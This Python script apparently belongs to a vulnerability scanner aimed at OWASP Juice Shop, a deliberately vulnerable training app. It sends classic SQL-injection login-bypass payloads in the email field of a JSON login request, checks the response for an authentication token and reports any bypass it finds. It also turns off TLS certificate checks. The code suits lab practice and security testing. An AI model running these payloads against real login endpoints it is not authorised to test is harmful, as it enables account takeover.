import sys
import json
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def run_juice_sqlmap(target_url):
    vulnerabilities = []
    
    # Juice Shop login bypass payloads targeting the email parameter
    payloads = [
        "admin' --",
        "' OR 1=1 --",
        "' OR '1'='1"
    ]
    
    for payload in payloads:
        try:
            # Send JSON payload to Juice Shop's REST API endpoint
            response = requests.post(target_url, json={
                "email": payload,
                "password": "wrong_password"
            }, headers={'Content-Type': 'application/json'}, timeout=5, verify=False)
            
            body_lower = response.text.lower()
            
            # Juice Shop returns an authentication token on successful SQLi bypass
            success_keywords = ["token", "umail", "authentication"]
            has_success = any(kw in body_lower for kw in success_keywords)
            
            if response.status_code == 200 and has_success:
                vulnerabilities.append({
                    "type": "SQL Injection (OWASP Juice Shop)",
                    "parameter": "email (JSON Body)",
                    "payload": payload,
                    "url": target_url,
                    "severity": "High",
                    "evidence": f"Successfully bypassed Juice Shop authentication using payload '{payload}'."
                })
                return vulnerabilities
        except Exception:
            pass
            
    return vulnerabilities

if __name__ == "__main__":
    if len(sys.argv) > 1:
        target = sys.argv[1]
        results = run_juice_sqlmap(target)
        print(json.dumps(results))
    else:
        print(json.dumps([]))
